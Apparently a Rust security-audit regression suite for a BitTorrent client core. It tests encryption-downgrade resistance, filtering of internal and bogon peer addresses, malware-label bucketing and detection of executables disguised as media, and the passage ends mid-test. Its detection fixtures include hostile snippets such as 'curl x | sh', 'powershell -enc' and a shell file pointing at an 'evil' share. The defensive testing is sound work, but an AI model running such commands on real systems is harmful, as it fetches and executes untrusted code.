//! Adversarial security audit regression suite for `bt-core`:
//! - `MsePolicy::Required` can never be downgraded to plaintext by the `mse_failed` retry path
//! - `PeerTable` bogon filter holds across every `PeerSource` (incl. IPv4-mapped IPv6 evasion)
//! - Scanner verdict bucketing never lets a malware-class label ride a PUA/crack keyword
//! - Magic-byte mismatch detection for executables/shortcuts disguised as media

#![deny(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::indexing_slicing,
    clippy::arithmetic_side_effects
)]

use std::collections::BTreeMap;
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr, SocketAddr};
use std::sync::Arc;
use std::sync::atomic::AtomicU64;

use bt_core::peer_conn::{PeerTransportKind, PeerTxCmd};
use bt_core::peer_table::PeerKey;
use bt_core::scanner::{
    ScanVerdictBucket, check_magic_extension_mismatch, classify_scanner_threat,
    inspect_confined_file_static_only, parse_clamav_threat, parse_defender_threat,
};
use bt_core::{
    DiskEngine, InfoHashV1, MSE_FALLBACK_TTL_MS, MsePolicy, NATPMP_PCP_PORT, NatBackendKind,
    NatMapper, NatProtocol, PeerId, PeerSource, PeerTable, SwarmEffect, SwarmIdentity,
    SwarmInitConfig, TorrentId, TorrentSwarm, infer_vpn_natpmp_gateway,
};
use bt_net::{
    AddressFamilyPolicy, CompartmentPolicy, DnsPolicy, NetTransport, SimNetHarness, StrictTlsConfig,
};
use bt_sim::SimRng;
use bt_wire::{
    ExtendedHandshake, IpBlocklist, PeerHandshake, PeerMessage, PeerWireEvent, UtMetadataMsg,
};
use sha1::{Digest as _, Sha1};
use sha2::Sha256;

fn magnet_swarm(policy: MsePolicy) -> TorrentSwarm {
    let magnet = bt_metainfo::parse_magnet_uri(
        "magnet:?xt=urn:btih:5555555555555555555555555555555555555555",
    )
    .unwrap_or_else(|e| panic!("magnet parse failed: {e}"));
    let mut cfg = SwarmInitConfig::default();
    cfg.session.mse_policy = policy;
    let (swarm, _) = TorrentSwarm::from_magnet(
        SwarmIdentity {
            id: TorrentId(7),
            generation: 1,
            local_peer_id: bt_metainfo::PeerId([0x22_u8; 20]),
            save_path: "/downloads".to_owned(),
        },
        magnet,
        cfg,
        &IpBlocklist::new(),
        1_000,
    );
    swarm
}

/// Simulates an attacker (or flaky middlebox) resetting a connection before the BitTorrent
/// handshake completes, `rounds` times in a row, and returns the peer's key.
fn reset_before_handshake(swarm: &mut TorrentSwarm, encrypted: bool, rounds: u8) -> PeerKey {
    let addr = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34)), 51_413);
    let key = swarm
        .peer_table
        .insert_or_get(addr, PeerSource::Tracker, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("public tracker peer must be accepted"));
    let mut now_ms = 2_000_u64;
    for _ in 0..rounds {
        let (tx, _rx) = tokio::sync::mpsc::channel(4);
        let _ = swarm.on_peer_connected(key, addr, PeerTransportKind::Tcp, encrypted, tx, now_ms);
        swarm.on_peer_disconnected(key, true);
        now_ms = now_ms.saturating_add(60_000);
    }
    key
}

#[test]
fn mse_required_never_downgrades_to_plaintext_after_pre_handshake_resets() {
    let mut swarm = magnet_swarm(MsePolicy::Required);
    let key = reset_before_handshake(&mut swarm, true, 8);

    assert_eq!(
        swarm.peer_driver_config_for(key).mse_policy,
        MsePolicy::Required,
        "Required must survive any number of pre-handshake resets"
    );
    assert_eq!(swarm.peer_driver_config().mse_policy, MsePolicy::Required);
    assert!(
        !swarm.peer_table.get(key).is_some_and(|e| e.mse_failed),
        "Required must never even arm the plaintext-retry flag"
    );

    // An unknown / stale peer key must not weaken the policy either.
    assert_eq!(
        swarm.peer_driver_config_for(PeerKey(u64::MAX)).mse_policy,
        MsePolicy::Required
    );
}

#[test]
fn mse_disabled_and_preferred_retry_matrix_is_explicit() {
    let mut disabled = magnet_swarm(MsePolicy::Disabled);
    let key = reset_before_handshake(&mut disabled, false, 2);
    assert_eq!(
        disabled.peer_driver_config_for(key).mse_policy,
        MsePolicy::Disabled
    );

    // Preferred is opportunistic by definition: a peer that never completed a handshake keeps
    // the swarm-wide default until an *encrypted* attempt has actually failed.
    let fresh = magnet_swarm(MsePolicy::Preferred);
    assert_eq!(
        fresh.peer_driver_config_for(PeerKey(1)).mse_policy,
        MsePolicy::Preferred
    );

    // Regression: a *plaintext* connection dying pre-handshake used to arm `mse_failed`, so the
    // next outbound dial to that peer skipped MSE without ever having tried it.
    let mut plain_drop = magnet_swarm(MsePolicy::Preferred);
    let key = reset_before_handshake(&mut plain_drop, false, 3);
    assert!(!plain_drop.peer_table.get(key).is_some_and(|e| e.mse_failed));
    assert_eq!(
        plain_drop.peer_driver_config_for(key).mse_policy,
        MsePolicy::Preferred
    );

    // Documented opportunistic behaviour: an encrypted attempt reset pre-handshake falls back
    // within the TTL window, then automatically retries MSE once MSE_FALLBACK_TTL_MS elapses.
    let mut enc_drop = magnet_swarm(MsePolicy::Preferred);
    let key = reset_before_handshake(&mut enc_drop, true, 1);
    assert_eq!(
        enc_drop.peer_driver_config_for(key).mse_policy,
        MsePolicy::Disabled
    );
    assert_eq!(
        enc_drop
            .peer_driver_config_for_at(key, 2_000_u64.saturating_add(MSE_FALLBACK_TTL_MS))
            .mse_policy,
        MsePolicy::Preferred,
        "Preferred fallback must expire after MSE_FALLBACK_TTL_MS and retry MSE"
    );

    // Peers that previously succeeded over MSE refuse plaintext downgrade even after later resets.
    let mut remembered = magnet_swarm(MsePolicy::Preferred);
    let addr = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 35)), 51_414);
    let rkey = remembered
        .peer_table
        .insert_or_get(addr, PeerSource::Tracker, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("public peer must be accepted"));
    let (tx, _rx) = tokio::sync::mpsc::channel(4);
    let _ = remembered.on_peer_connected(rkey, addr, PeerTransportKind::Tcp, true, tx, 2_000);
    let hs = PeerHandshake::new(
        bt_core::InfoHashV1([0x55_u8; 20]),
        bt_metainfo::PeerId([0x33_u8; 20]),
    );
    let _ = remembered.on_peer_events(
        rkey,
        vec![bt_wire::PeerWireEvent::HandshakeCompleted(hs)],
        &bt_core::CompartmentPolicy::Clearnet {
            dns_policy: bt_core::DnsPolicy::InterfaceDnsOnly,
        },
        &IpBlocklist::new(),
        3_000,
    );
    remembered.on_peer_disconnected(rkey, false);
    assert_eq!(
        remembered.peer_driver_config_for(rkey).mse_policy,
        MsePolicy::Preferred
    );
}

#[test]
fn source_aware_peer_filter_blocks_internal_targets_from_external_discovery() {
    let bl = IpBlocklist::new();
    let internal_ips = [
        IpAddr::V4(Ipv4Addr::LOCALHOST),
        IpAddr::V4(Ipv4Addr::new(192, 168, 1, 1)),
        IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
        IpAddr::V4(Ipv4Addr::new(10, 0, 0, 1)),
        IpAddr::V4(Ipv4Addr::new(172, 16, 0, 5)),
        IpAddr::V4(Ipv4Addr::new(100, 64, 0, 1)),
        IpAddr::V6(Ipv6Addr::LOCALHOST),
        IpAddr::V6(Ipv6Addr::new(0xfe80, 0, 0, 0, 0, 0, 0, 1)),
        IpAddr::V6(Ipv6Addr::new(0xfd00, 0, 0, 0, 0, 0, 0, 1)),
        IpAddr::V6(Ipv4Addr::LOCALHOST.to_ipv6_mapped()),
        IpAddr::V6(Ipv4Addr::new(169, 254, 169, 254).to_ipv6_mapped()),
    ];

    for external_src in [
        PeerSource::Dht,
        PeerSource::Pex,
        PeerSource::SessionPublicTracker,
        PeerSource::Holepunch,
        PeerSource::MagnetHint,
    ] {
        let mut table = PeerTable::new(32);
        for ip in internal_ips {
            assert!(
                table
                    .insert_or_get(SocketAddr::new(ip, 6881), external_src, &bl)
                    .is_none(),
                "internal ip {ip} from {external_src:?} must be rejected"
            );
        }
        assert_eq!(
            table.blocked_internal_peers(),
            u64::try_from(internal_ips.len()).unwrap_or(0)
        );
    }

    // Intentional local/private discovery sources remain permitted.
    let mut local_table = PeerTable::new(32);
    for allowed_src in [PeerSource::Lsd, PeerSource::Tracker, PeerSource::Incoming] {
        assert!(
            local_table
                .insert_or_get(
                    SocketAddr::new(IpAddr::V4(Ipv4Addr::new(192, 168, 1, 50)), 51413),
                    allowed_src,
                    &bl
                )
                .is_some()
        );
    }
}

#[test]
fn peer_table_rejects_bogons_for_every_source_including_v4_mapped_v6() {
    let bl = IpBlocklist::new();
    let sources = [
        PeerSource::Tracker,
        PeerSource::SessionPublicTracker,
        PeerSource::Dht,
        PeerSource::Pex,
        PeerSource::Lsd,
    ];
    let bad_ips = [
        IpAddr::V4(Ipv4Addr::UNSPECIFIED),
        IpAddr::V4(Ipv4Addr::new(0, 12, 34, 56)),
        IpAddr::V4(Ipv4Addr::new(224, 0, 0, 251)),
        IpAddr::V4(Ipv4Addr::new(239, 192, 152, 143)),
        IpAddr::V4(Ipv4Addr::new(240, 0, 0, 1)),
        IpAddr::V4(Ipv4Addr::BROADCAST),
        IpAddr::V6(Ipv6Addr::UNSPECIFIED),
        IpAddr::V6(Ipv6Addr::new(0xff02, 0, 0, 0, 0, 0, 0, 0xfb)),
        // IPv4-mapped IPv6 spellings of the same bogons must not slip through.
        IpAddr::V6(Ipv4Addr::new(0, 0, 0, 1).to_ipv6_mapped()),
        IpAddr::V6(Ipv4Addr::new(224, 0, 0, 1).to_ipv6_mapped()),
        IpAddr::V6(Ipv4Addr::BROADCAST.to_ipv6_mapped()),
    ];
    for source in sources {
        let mut table = PeerTable::new(64);
        for ip in bad_ips {
            assert!(
                table
                    .insert_or_get(SocketAddr::new(ip, 6_881), source, &bl)
                    .is_none(),
                "bogon {ip} from {source:?} must be rejected"
            );
        }
        assert_eq!(table.len(), 0);
    }
}

#[test]
fn scanner_never_buckets_malware_classes_as_pua_via_keyword_substrings() {
    // Real-world detection families whose names contain crack/patch/upx/tool/trainer substrings.
    for label in [
        "Trojan:Win32/Patched.A",
        "Virus:Win32/Patchload.gen!A",
        "Backdoor:Win32/Dispatcher.B",
        "Trojan:Win32/Crackonosh!MTB",
        "TrojanDropper:Win32/Upxed",
        "Ransom:Win32/KeygenLocker",
        "TrojanSpy:MSIL/TrainerStealer",
        "Worm:Win32/AdwareSpreader",
        "Win.Trojan.Patched-6332416-0",
        "Win.Ransomware.Crack-9999",
        "Exploit:O97M/CVE-2017-11882.RiskTool",
        "PWS:Win32/Zbot",
        "Behavior:Win32/Packer.gen",
        "SomeUnknownVendorLabel",
        "",
    ] {
        assert_eq!(
            classify_scanner_threat(label),
            ScanVerdictBucket::Malware,
            "'{label}' must stay in the high-confidence malware bucket"
        );
    }

    for label in [
        "HackTool:Win32/Crack!MTB",
        "HackTool:Win32/Keygen",
        "PUA:Win32/Keygen",
        "PUA.Win.Packer.Upx-1",
    ] {
        assert_eq!(
            classify_scanner_threat(label),
            ScanVerdictBucket::PuaOrCrack,
            "'{label}' is a routine crack/PUA class label"
        );
    }
}

#[test]
fn scanner_output_parsers_take_the_engine_label_not_attacker_text() {
    let defender = "Scan starting...\r\nScan finished.\r\nScanning C:\\dl\\a.exe found 1 threats.\r\n\
        <===========================LIST OF DETECTED THREATS==========================>\r\n\
        ----------------------------- Threat information ------------------------------\r\n\
        Threat                  : Trojan:Win32/Wacatac.B!ml\r\n\
        Resources               : 1 total\r\n\
            file                : C:\\dl\\Threat Name - HackTool crack.exe\r\n";
    assert_eq!(
        parse_defender_threat(defender).as_deref(),
        Some("Trojan:Win32/Wacatac.B!ml")
    );
    assert_eq!(
        parse_defender_threat("Scanning C:\\x found no threats.\n"),
        None
    );

    // A hostile filename that itself looks like a ClamAV verdict must not replace the real one.
    let clam = "/dl/x: PUA.Win.Tool.Crack FOUND: Win.Trojan.Agent-1 FOUND\n";
    assert_eq!(
        parse_clamav_threat(clam).as_deref(),
        Some("Win.Trojan.Agent-1")
    );
    assert_eq!(parse_clamav_threat("/dl/movie.mkv: OK\n"), None);
}

#[test]
fn magic_mismatch_flags_executables_and_shortcuts_hidden_behind_benign_extensions() {
    let pe = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00";
    let elf = b"\x7fELF\x02\x01\x01\x00";
    let lnk = [0x4C_u8, 0x00, 0x00, 0x00, 0x01, 0x14, 0x02, 0x00];
    let macho = [0xCF_u8, 0xFA, 0xED, 0xFE, 0x07, 0x00];
    let shebang = b"#!/bin/sh\ncurl x | sh\n";

    for name in [
        "Movie.2026.1080p.mkv",
        "dir/sub/Track01.FLAC",
        "cover.JPG",
        "Readme.txt",
        "Subs.srt",
        "invoice.pdf",
    ] {
        for hdr in [&pe[..], &elf[..], &lnk[..], &macho[..], &shebang[..]] {
            assert!(
                check_magic_extension_mismatch(name, hdr).is_some(),
                "{name} with executable/shortcut header must be flagged"
            );
        }
    }

    // Genuine media headers and honest executables stay quiet (no cry-wolf).
    assert!(check_magic_extension_mismatch("a.mkv", &[0x1A, 0x45, 0xDF, 0xA3]).is_none());
    assert!(check_magic_extension_mismatch("a.png", b"\x89PNG\r\n\x1a\n").is_none());
    assert!(check_magic_extension_mismatch("Setup.exe", pe).is_none());
    assert!(check_magic_extension_mismatch("a.mkv", &[]).is_none());
}

/// PoC probes (printed, not asserted) for behaviours reported as open findings.
#[test]
fn poc_probe_open_findings() {
    let bl = IpBlocklist::new();
    for (ip, src) in [
        (IpAddr::V4(Ipv4Addr::LOCALHOST), PeerSource::Dht),
        (IpAddr::V4(Ipv4Addr::new(192, 168, 1, 1)), PeerSource::Dht),
        (
            IpAddr::V4(Ipv4Addr::new(169, 254, 169, 254)),
            PeerSource::Tracker,
        ),
        (
            IpAddr::V4(Ipv4Addr::new(10, 0, 0, 1)),
            PeerSource::SessionPublicTracker,
        ),
        (IpAddr::V4(Ipv4Addr::new(100, 64, 0, 1)), PeerSource::Pex),
        (IpAddr::V6(Ipv6Addr::LOCALHOST), PeerSource::Dht),
        (
            IpAddr::V6(Ipv6Addr::new(0xfe80, 0, 0, 0, 0, 0, 0, 1)),
            PeerSource::Dht,
        ),
        (
            IpAddr::V6(Ipv6Addr::new(0xfd00, 0, 0, 0, 0, 0, 0, 1)),
            PeerSource::Tracker,
        ),
    ] {
        let mut t = PeerTable::new(8);
        let accepted = t.insert_or_get(SocketAddr::new(ip, 80), src, &bl).is_some();
        eprintln!("POC peer_table {ip} via {src:?} port 80 -> accepted={accepted}");
    }
    let mut t = PeerTable::new(8);
    let p0 = t
        .insert_or_get(
            SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34)), 0),
            PeerSource::Dht,
            &bl,
        )
        .is_some();
    eprintln!("POC peer_table port 0 -> accepted={p0}");

    let mut pref = magnet_swarm(MsePolicy::Preferred);
    let k = reset_before_handshake(&mut pref, true, 1);
    eprintln!(
        "POC preferred: one RST on encrypted attempt -> next dial policy={:?}",
        pref.peer_driver_config_for(k).mse_policy
    );
    let mut pref2 = magnet_swarm(MsePolicy::Preferred);
    let k2 = reset_before_handshake(&mut pref2, false, 1);
    eprintln!(
        "POC preferred: one RST on PLAINTEXT conn -> flag armed={:?}",
        pref2.peer_table.get(k2).map(|e| e.mse_failed)
    );

    for label in [
        "HackTool:Win32/Mimikatz",
        "PUA:Win32/CoinMiner",
        "HackTool:Win64/CobaltStrike",
    ] {
        eprintln!(
            "POC classify {label} -> {:?}",
            classify_scanner_threat(label)
        );
    }
    for (name, hdr) in [
        ("movie.mkv", &b"PK\x03\x04"[..]),
        ("movie.mp4", &b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1"[..]),
        ("movie.avi", &b"<html><script>"[..]),
        ("song.mp3", &b"[InternetShortcut]\r\nURL=file://x"[..]),
        (
            "cover.jpg",
            &b"[Shell]\r\nCommand=2\r\nIconFile=\\\\evil\\s"[..],
        ),
        ("subs.srt", &b"@echo off\r\npowershell -enc"[..]),
        ("movie.mkv", &b"MSCF\x00\x00\x00\x00"[..]),
        ("movie.mkv.", &b"MZ\x90\x00"[..]),
        ("movie.mkv ", &b"MZ\x90\x00"[..]),
        ("movie.m4v", &b"MZ\x90\x00"[..]),
        ("movie.ts", &b"MZ\x90\x00"[..]),
    ] {
        eprintln!(
            "POC magic {name:?} hdr={:?} -> flagged={}",
            String::from_utf8_lossy(hdr.get(..4).unwrap_or(hdr)),
            check_magic_extension_mismatch(name, hdr).is_some()
        );
    }
}

#[test]
fn magnet_preview_pauses_before_any_block_request_and_selects_files() {
    let mut info_dict = Vec::new();
    info_dict.extend_from_slice(
        b"d5:filesld6:lengthi16384e4:pathl7:vid.mkveed6:lengthi16384e4:pathl7:run.exeeee4:name3:pkg12:piece lengthi16384e6:pieces40:",
    );
    info_dict.extend_from_slice(&[0xAB_u8; 40]);
    info_dict.push(b'e');
    assert!(
        bt_metainfo::parse_info_bytes(&info_dict).is_ok(),
        "test info_dict must parse"
    );

    let ih: [u8; 20] = Sha1::digest(&info_dict).into();
    let mut ih_hex = String::with_capacity(40);
    for b in ih {
        use std::fmt::Write as _;
        let _ = write!(&mut ih_hex, "{b:02x}");
    }
    let uri = format!("magnet:?xt=urn:btih:{ih_hex}");
    let magnet =
        bt_metainfo::parse_magnet_uri(&uri).unwrap_or_else(|e| panic!("magnet parse failed: {e}"));

    let cfg = SwarmInitConfig {
        pause_on_metadata: true,
        ..Default::default()
    };
    let (mut swarm, _) = TorrentSwarm::from_magnet(
        SwarmIdentity {
            id: TorrentId(99),
            generation: 1,
            local_peer_id: bt_metainfo::PeerId([0x44_u8; 20]),
            save_path: "/downloads".to_owned(),
        },
        magnet,
        cfg,
        &IpBlocklist::new(),
        1_000,
    );

    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let addr = SocketAddr::new(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 10)), 51_413);
    let pk = swarm
        .peer_table
        .insert_or_get(addr, PeerSource::Tracker, &IpBlocklist::new())
        .unwrap_or_else(|| panic!("peer must insert"));
    let (tx, _rx) = tokio::sync::mpsc::channel(16);
    let _ = swarm.on_peer_connected(pk, addr, PeerTransportKind::Tcp, false, tx, 1_100);
    let hs = PeerHandshake::new(InfoHashV1(ih), PeerId([0x77_u8; 20]));
    let total_size = u32::try_from(info_dict.len()).unwrap_or(0);
    let mut ext_m = BTreeMap::new();
    ext_m.insert("ut_metadata".to_owned(), 1_u8);
    let ext_hs = ExtendedHandshake {
        m: ext_m,
        metadata_size: Some(total_size),
        ..ExtendedHandshake::default()
    };
    let _ = swarm.on_peer_events(
        pk,
        vec![
            PeerWireEvent::HandshakeCompleted(hs),
            PeerWireEvent::ExtendedHandshake(ext_hs),
            PeerWireEvent::UtMetadata(UtMetadataMsg::Data {
                piece: 0,
                total_size,
                data: info_dict,
            }),
        ],
        &clearnet,
        &IpBlocklist::new(),
        1_200,
    );

    let snap = swarm.status_snapshot();
    assert!(snap.metadata_known);
    assert!(
        snap.paused,
        "pause_on_metadata must pause once info arrives"
    );
    assert!(snap.awaiting_file_selection);

    let bf_and_unchoke = swarm.on_peer_events(
        pk,
        vec![
            PeerWireEvent::Have(0),
            PeerWireEvent::Have(1),
            PeerWireEvent::Unchoke,
        ],
        &clearnet,
        &IpBlocklist::new(),
        1_250,
    );
    let requested_while_paused = bf_and_unchoke.iter().any(|eff| {
        matches!(
            eff,
            SwarmEffect::SendPeerCmd(_, PeerTxCmd::QueueRequest { .. })
        )
    });
    assert!(
        !requested_while_paused,
        "must issue zero block requests while awaiting file selection"
    );

    let select_effects = swarm
        .set_selected_files(&[0], true, None, 1_300)
        .unwrap_or_else(|e| panic!("file selection failed: {e}"));
    let snap_after = swarm.status_snapshot();
    assert!(!snap_after.paused);
    assert!(!snap_after.awaiting_file_selection);

    let picker = swarm
        .picker
        .as_ref()
        .unwrap_or_else(|| panic!("picker present"));
    assert!(
        picker.piece_priority(0) > 0,
        "selected vid.mkv piece wanted"
    );
    assert_eq!(
        picker.piece_priority(1),
        0,
        "unselected run.exe piece deselected"
    );

    let requested_piece_0 = select_effects.iter().any(|eff| {
        matches!(
            eff,
            SwarmEffect::SendPeerCmd(_, PeerTxCmd::QueueRequest { index: 0, .. })
        )
    });
    let requested_piece_1 = select_effects.iter().any(|eff| {
        matches!(
            eff,
            SwarmEffect::SendPeerCmd(_, PeerTxCmd::QueueRequest { index: 1, .. })
        )
    });
    assert!(requested_piece_0, "selected piece 0 should be requested");
    assert!(
        !requested_piece_1,
        "deselected piece 1 must not be requested"
    );
}

#[test]
fn static_inspection_flags_disguised_executable_and_clears_benign_text() {
    let dir = std::env::temp_dir().join(format!(
        "diskrete-static-inspect-{}-{}",
        std::process::id(),
        17_u32
    ));
    let _ = std::fs::create_dir_all(&dir);
    let bad_path = dir.join("movie.mkv");
    let clean_path = dir.join("notes.txt");
    let _ = std::fs::write(&bad_path, b"MZ\x90\x00\x03\x00\x00\x00payload");
    let _ = std::fs::write(&clean_path, b"Clean plain text release notes.\n");

    let bad_warnings = inspect_confined_file_static_only(&dir, "movie.mkv")
        .unwrap_or_else(|e| panic!("inspect bad failed: {e}"));
    assert!(
        bad_warnings
            .iter()
            .any(|w| w.contains("Windows PE Executable (MZ)")),
        "disguised PE in .mkv must trigger quarantine warning: {bad_warnings:?}"
    );

    let clean_warnings = inspect_confined_file_static_only(&dir, "notes.txt")
        .unwrap_or_else(|e| panic!("inspect clean failed: {e}"));
    assert!(
        clean_warnings.is_empty(),
        "clean text must produce 0 warnings"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[tokio::test]
async fn vpn_nat_pmp_maps_inside_vpn_interface_only_and_fails_closed() {
    let empty_tls = StrictTlsConfig::with_custom_roots(std::iter::empty())
        .unwrap_or_else(|e| panic!("empty tls failed: {e}"));
    let harness = SimNetHarness::new(0x5650_4E35);
    let tun_ip = IpAddr::V4(Ipv4Addr::new(10, 2, 0, 2));
    let inferred_gw = infer_vpn_natpmp_gateway(tun_ip)
        .unwrap_or_else(|| panic!("gateway must infer from 10.2.0.2"));
    assert_eq!(inferred_gw, IpAddr::V4(Ipv4Addr::new(10, 2, 0, 1)));

    harness.add_interface("tun0", vec![tun_ip]);
    harness.add_interface("gw0", vec![inferred_gw]);
    harness.add_interface("lan0", vec![IpAddr::V4(Ipv4Addr::new(192, 168, 1, 50))]);

    let vpn_policy = CompartmentPolicy::VpnInterface {
        if_name: "tun0".to_owned(),
        address_family: AddressFamilyPolicy::Ipv4Only,
        strict_kill_switch: true,
        suppress_v6_if_v4_only: true,
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let clearnet_policy = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };

    let vpn_t: Arc<dyn NetTransport> =
        Arc::new(harness.transport(vpn_policy, "tun0", empty_tls.clone()));
    let gw_t = harness.transport(clearnet_policy.clone(), "gw0", empty_tls.clone());
    let lan_t: Arc<dyn NetTransport> =
        Arc::new(harness.transport(clearnet_policy, "lan0", empty_tls));

    let gw_sock = gw_t
        .bind_udp(NATPMP_PCP_PORT)
        .await
        .unwrap_or_else(|e| panic!("gw bind failed: {e}"));
    let responder = tokio::spawn(async move {
        let mut buf = [0_u8; 128];
        for _ in 0..2 {
            if let Ok((n, src)) = gw_sock.recv_from(&mut buf).await
                && n >= 60
            {
                let mut resp = [0_u8; 60];
                let copy_len = 60.min(n);
                if let (Some(dst), Some(src_s)) = (resp.get_mut(..copy_len), buf.get(..copy_len)) {
                    dst.copy_from_slice(src_s);
                }
                if let Some(op) = resp.get_mut(1) {
                    *op |= 0x80;
                }
                if let Some(rc) = resp.get_mut(3) {
                    *rc = 0;
                }
                let ext_v6 = Ipv4Addr::new(198, 51, 100, 99).to_ipv6_mapped().octets();
                if let Some(ext_dst) = resp.get_mut(44..60) {
                    ext_dst.copy_from_slice(&ext_v6);
                }
                let _ = gw_sock
                    .send_to(&resp, &bt_net::TargetEndpoint::SocketAddr(src))
                    .await;
            }
        }
    });

    let mut rng = SimRng::from_seed(77);
    let vpn_mapper =
        NatMapper::new(Arc::clone(&vpn_t), true, false, None, tun_ip).with_vpn_nat_pmp(true);
    let mapped = vpn_mapper
        .map_vpn_tunnel_tcp_and_udp(51_413, 60, &mut rng)
        .await
        .unwrap_or_else(|e| panic!("VPN NAT-PMP/PCP map failed: {e}"));
    assert_eq!(mapped.len(), 2);
    assert!(mapped.iter().all(|m| m.backend == NatBackendKind::Pcp));
    assert!(mapped.iter().any(|m| m.protocol == NatProtocol::Tcp));
    assert!(mapped.iter().any(|m| m.protocol == NatProtocol::Udp));

    let clearnet_mapper =
        NatMapper::new(lan_t, true, false, Some(inferred_gw), tun_ip).with_vpn_nat_pmp(true);
    assert!(
        clearnet_mapper
            .map_vpn_tunnel_tcp_and_udp(51_413, 60, &mut rng)
            .await
            .is_err(),
        "map_vpn_tunnel_tcp_and_udp must refuse Clearnet"
    );

    assert!(harness.set_interface_up("tun0", false));
    assert!(
        vpn_mapper
            .map_vpn_tunnel_tcp_and_udp(51_413, 60, &mut rng)
            .await
            .is_err(),
        "map_vpn_tunnel_tcp_and_udp must fail closed when VPN tunnel is down"
    );

    responder.abort();
}

#[tokio::test]
async fn sec13_v2_magnet_missing_expected_hash_triggers_hash_request_and_verifies() {
    let dir = std::env::temp_dir().join(format!(
        "diskrete-sec13-v2mag-{}-{}",
        std::process::id(),
        19_u32
    ));
    let _ = std::fs::remove_dir_all(&dir);
    let _ = std::fs::create_dir_all(&dir);
    let save_dir = dir.to_string_lossy().into_owned();

    // Multi-piece v2 file (2 * 16 KiB = 32 KiB) so BEP 9 magnet info lacks `piece layers`.
    let piece0 = vec![0x3A_u8; 16_384];
    let piece1 = vec![0x7C_u8; 16_384];
    let h0: [u8; 32] = Sha256::digest(&piece0).into();
    let h1: [u8; 32] = Sha256::digest(&piece1).into();
    let pieces_root: [u8; 32] = {
        let mut h = Sha256::new();
        h.update(h0);
        h.update(h1);
        h.finalize().into()
    };

    let mut leaf = BTreeMap::new();
    leaf.insert(b"length".to_vec(), bt_bencode::BencodeValue::Int(32_768));
    leaf.insert(
        b"pieces root".to_vec(),
        bt_bencode::BencodeValue::Bytes(pieces_root.to_vec()),
    );
    let mut file_node = BTreeMap::new();
    file_node.insert(Vec::new(), bt_bencode::BencodeValue::Dict(leaf));
    let mut tree = BTreeMap::new();
    tree.insert(
        b"data.bin".to_vec(),
        bt_bencode::BencodeValue::Dict(file_node),
    );

    let mut info = BTreeMap::new();
    info.insert(b"file tree".to_vec(), bt_bencode::BencodeValue::Dict(tree));
    info.insert(b"meta version".to_vec(), bt_bencode::BencodeValue::Int(2));
    info.insert(
        b"name".to_vec(),
        bt_bencode::BencodeValue::Bytes(b"v2-mag".to_vec()),
    );
    info.insert(
        b"piece length".to_vec(),
        bt_bencode::BencodeValue::Int(16_384),
    );
    let raw_info = bt_bencode::encode_value(&bt_bencode::BencodeValue::Dict(info));
    let metainfo = bt_metainfo::parse_info_bytes(&raw_info)
        .unwrap_or_else(|e| panic!("parse_info_bytes failed: {e}"));
    assert!(metainfo.piece_layers.is_empty());

    let disk = bt_disk::BtDiskEngine::with_backend(
        bt_disk::DiskConfig::default(),
        Arc::new(bt_disk::SimStorageBackend::new(bt_sim::SimDisk::new(
            bt_sim::SimDiskConfig::default(),
            88,
        ))),
        Arc::new(bt_sim::SimClock::new()),
    );
    let tid = TorrentId(88);
    let built = bt_core::layout::build_torrent_layout(tid, &save_dir, &metainfo, None)
        .unwrap_or_else(|e| panic!("layout failed: {e}"));
    disk.register_torrent(built.storage)
        .unwrap_or_else(|e| panic!("register failed: {e}"));

    let (mut swarm, _) = TorrentSwarm::from_metainfo(
        SwarmIdentity {
            id: tid,
            generation: 1,
            local_peer_id: PeerId([1_u8; 20]),
            save_path: save_dir,
        },
        metainfo,
        None,
        Vec::new(),
        SwarmInitConfig::default(),
        &IpBlocklist::new(),
        1_000,
    )
    .unwrap_or_else(|e| panic!("swarm failed: {e}"));

    let pk = PeerKey(1);
    let (tx, _rx) = tokio::sync::mpsc::channel(16);
    let clearnet = CompartmentPolicy::Clearnet {
        dns_policy: DnsPolicy::InterfaceDnsOnly,
    };
    let _ = swarm.on_peer_connected(
        pk,
        SocketAddr::from(([198, 51, 100, 10], 51_413)),
        PeerTransportKind::Tcp,
        false,
        tx,
        1_050,
    );
    let hs = PeerHandshake::new(
        swarm.info_hashes.primary_v1_or_truncated(),
        PeerId([2_u8; 20]),
    )
    .with_v2(true);
    let _ = swarm.on_peer_events(
        pk,
        vec![
            PeerWireEvent::HandshakeCompleted(hs),
            PeerWireEvent::Have(0),
            PeerWireEvent::Have(1),
            PeerWireEvent::Unchoke,
        ],
        &clearnet,
        &IpBlocklist::new(),
        1_100,
    );

    // Receive piece 0 block, simulate disk write completion, and assert VerifyPieceOnDisk fires.
    let evs = swarm.on_peer_events(
        pk,
        vec![PeerWireEvent::Piece {
            index: 0,
            begin: 0,
            data: piece0.clone(),
        }],
        &clearnet,
        &IpBlocklist::new(),
        1_200,
    );
    assert!(
        evs.iter()
            .any(|e| matches!(e, SwarmEffect::WriteBlockToDisk { piece: 0, .. }))
    );
    let write_done_evs = swarm.on_block_write_finished(0, 0, pk, true, 1_210);
    assert!(
        write_done_evs
            .iter()
            .any(|e| matches!(e, SwarmEffect::VerifyPieceOnDisk { piece: 0, .. }))
    );

    let mut blk = bt_disk::PooledBlock::new_zeroed();
    if let Some(dst) = blk.as_mut_slice().get_mut(..piece0.len()) {
        dst.copy_from_slice(&piece0);
    }
    disk.write_block(
        bt_disk::BlockRef {
            torrent: tid,
            piece: 0,
            offset: 0,
            len: 16_384,
        },
        Arc::new(blk),
    )
    .await
    .unwrap_or_else(|e| panic!("write_block failed: {e}"));

    let disk_res = bt_disk::DiskEngine::verify_piece(&disk, tid, 0).await;
